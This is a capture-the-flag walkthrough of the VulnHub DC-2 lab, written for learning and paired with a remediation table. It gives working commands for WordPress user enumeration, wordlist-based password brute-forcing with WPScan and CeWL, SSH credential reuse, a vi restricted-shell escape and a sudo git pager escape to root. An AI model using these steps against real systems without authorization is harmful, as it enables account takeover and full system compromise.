# DC-2 — VulnHub Boot2Root

A beginner-friendly boot2root lab covering network reconnaissance, WordPress enumeration, custom wordlist generation with CeWL, credential testing with WPScan, SSH access, restricted-shell escape, and Linux privilege escalation through a sudo-enabled `git` binary.

> **Lab safety:** This walkthrough documents an intentionally vulnerable VulnHub virtual machine in an isolated lab network. Only use these techniques on systems you own or are explicitly authorized to test.

## Lab details

| Item | Details |
|---|---|
| Platform | VulnHub — DC-2 |
| Target | DC-2 virtual machine |
| Target IP during this reproduction | `172.16.0.48` |
| Attacker IP during this reproduction | `172.16.0.2` |
| Attacker OS | Parrot OS |
| Main services | HTTP (80), SSH (7744) |
| Web application | WordPress 4.7.10 |
| SSH service | OpenSSH 6.7p1 Debian |
| Initial access | WordPress credentials reused for SSH |
| Privilege escalation | Sudo `/usr/bin/git` pager escape |

**Network note:** The original walkthrough used `172.16.0.11` as the target. I reproduced the lab on a different isolated subnet; the screenshots in this folder use `172.16.0.48` for DC-2 and `172.16.0.2` for the attacker.

## Attack path

1. Discover the DC-2 host on the lab network.
2. Scan all TCP ports and identify HTTP and SSH on port 7744.
3. Map the target IP to `dc-2` in `/etc/hosts`.
4. Enumerate WordPress users with WPScan.
5. Generate a targeted wordlist from the website using CeWL.
6. Recover WordPress credentials and access the admin area.
7. Reuse the recovered `tom` credentials to connect over SSH.
8. Read Flag 3 and escape the restricted shell using `vi`.
9. Switch to `jerry` and inspect sudo permissions.
10. Abuse the passwordless sudo permission for `git` to obtain a root shell and read the final flag.

---

## 1. Reconnaissance

### Host discovery

Discover live hosts on the lab subnet:

```bash
sudo nmap -Pn 172.16.0.0/24
```

The sweep identified the DC-2 machine at `172.16.0.48`.

![Network discovery](Screenshots/01-network-discovery.png)

### Full port and service enumeration

Scan all 65,535 TCP ports and identify the running services:

```bash
sudo nmap -Pn -A -T5 -p- 172.16.0.48
```

The scan identified:

| Port | Service | Finding |
|---|---|---|
| 80/tcp | HTTP | Apache httpd 2.4.10 (Debian), WordPress 4.7.10 |
| 7744/tcp | SSH | OpenSSH 6.7p1 Debian |

SSH was running on a non-standard port, 7744.

![Port and service enumeration](Screenshots/02-port-enumeration.png)

## 2. Hostname resolution and Flag 1

The WordPress site expects requests to use its configured hostname, `dc-2`. I added a local mapping on the attacking machine:

```bash
sudo nano /etc/hosts
```

Entry:

```text
172.16.0.48 dc-2
```

![Hosts file configuration](Screenshots/03-hosts-file-configuration.png)

I then browsed to `http://dc-2` and opened the Flag page, which displayed Flag 1 and hinted at using CeWL and trying multiple accounts.

![Flag 1](Screenshots/04-wordpress-flag1.png)

## 3. WordPress enumeration and credential discovery

### Enumerating WordPress users

I used WPScan to enumerate the WordPress installation and its users:

```bash
wpscan --url http://dc-2 -e
```

The enumeration identified three usernames:

- `admin`
- `jerry`
- `tom`

I saved the usernames in `wp-creds.txt` for the password audit.

![WordPress user enumeration](Screenshots/05-wordpress-user-enumeration.png)

### Generating a custom wordlist with CeWL

The hint on the Flag page suggested that useful passwords could be found in the website's own content. I used CeWL to crawl the Flag page URL to a link depth of five and save extracted words:

```bash
cewl -d 5 -w cewlfile.txt http://dc-2/index.php/flag/s
```

![Custom wordlist generation](Screenshots/06-custom-wordlist-generation.png)

### Testing WordPress credentials

I used WPScan's password-auditing feature with the enumerated usernames and the generated wordlist:

```bash
wpscan --url http://dc-2 -U wp-creds.txt -P cewlfile.txt
```

The test identified these valid credentials:

| Username | Password |
|---|---|
| `jerry` | `adipiscing` |
| `tom` | `parturient` |

![Discovered WordPress credentials](Screenshots/07-wordpress-credentials.png)

Logging in to `http://dc-2/wp-admin` exposed Flag 2, which pointed toward another entry point.

![Flag 2](Screenshots/08-flag2.png)

## 4. SSH access and restricted shell

### Connecting as tom

I reused the recovered `tom` password to connect to the SSH service on port 7744:

```bash
ssh tom@dc-2 -p 7744
```

The connection opened a restricted shell as `tom`.

![SSH access as tom](Screenshots/09-ssh-access.png)

### Reading Flag 3

Common commands such as `cat` were unavailable in the restricted environment. I inspected the permitted binaries and used `less` to read the flag:

```bash
ls -al /usr/bin
less flag3.txt
```

Flag 3 contained a hint to switch to the `jerry` account.

![Flag 3](Screenshots/10-flag3.png)

### Escaping the restricted shell with vi

Because `vi` was available, I used its shell escape to start Bash:

```bash
vi flag3.txt
```

Inside `vi`, I entered:

```vim
:set shell=/bin/bash
:shell
```

This spawned a Bash shell. I then restored the normal command search path:

```bash
export PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin
```

![Restricted shell escape](Screenshots/11-restricted-shell-escape.png)

**Evidence note:** The current screenshot shows the PATH restoration after the escape, rather than the `vi` commands themselves.

## 5. Switching to jerry and Flag 4

With the unrestricted shell available, I switched to `jerry` using the password recovered during WordPress enumeration:

```bash
su jerry
```

Reading `flag4.txt` revealed the final hint: “Go on - git outta here!!!!”

![Access as jerry](Screenshots/12-jerry-access.png)

![Flag 4](Screenshots/13-flag4.png)

## 6. Privilege escalation — sudo git

### Enumerating sudo permissions

I checked the commands that `jerry` was allowed to run with sudo:

```bash
sudo -l
```

The output showed:

```text
(root) NOPASSWD: /usr/bin/git
```

This meant `jerry` could run Git as root without entering a password.

![Sudo permissions enumeration](Screenshots/14-sudo-permissions-enumeration.png)

### Obtaining a root shell

I launched Git's help page:

```bash
sudo git branch --help config
```

The help page opened in a pager. From inside the pager, I used its command escape to start a shell:

```text
!/bin/sh
```

This provided a root shell because Git had been launched through the passwordless sudo rule.

![Root shell](Screenshots/15-root-access.png)

### Final flag

From the root shell, I navigated to the root directory and read the final flag:

```bash
cd /
cd root
ls
cat final-flag.txt
```

The output displayed the DC-2 completion message.

![Final flag](Screenshots/16-final-flag.png)

---

## Findings and remediation

| Finding | Security impact | Defensive measure |
|---|---|---|
| WordPress user enumeration | Exposed valid account names for password testing | Restrict unnecessary user enumeration endpoints and author archives. |
| Weak, content-derived passwords | Allowed credentials to be recovered using a targeted wordlist | Enforce strong, unique passwords unrelated to public website content. |
| Password reuse between WordPress and SSH | A web credential also provided SSH access | Use unique credentials for each service and prefer SSH keys. |
| Escapable restricted shell | An allowed editor could spawn an unrestricted shell | Do not rely on restricted shells or PATH restrictions as a security boundary; remove shell-capable editors and use stronger isolation. |
| Passwordless sudo access to Git | Allowed a low-privileged user to obtain a root shell | Apply least privilege and avoid unrestricted sudo access to interactive programs such as Git. |

## What I learned

- How to discover hosts and enumerate all TCP ports with Nmap.
- Why hostname resolution can matter when testing web applications.
- How to enumerate WordPress users with WPScan.
- How CeWL can generate a targeted wordlist from website content.
- How password reuse can turn a web application credential into SSH access.
- How an editor such as `vi` can escape a restricted shell.
- How sudo permissions on interactive programs can lead to privilege escalation.
- Why least privilege and strong, unique credentials are important defensive controls.

## Completion notes

I completed the DC-2 reproduction with some AI assistance specifically for the privilege-escalation section. The target and attacker IP addresses in this writeup reflect the reproduction shown in the screenshots.

The screenshots document the reconnaissance, WordPress enumeration, credential discovery, SSH access, flags, restricted-shell PATH restoration, sudo permissions, root shell, and final flag.
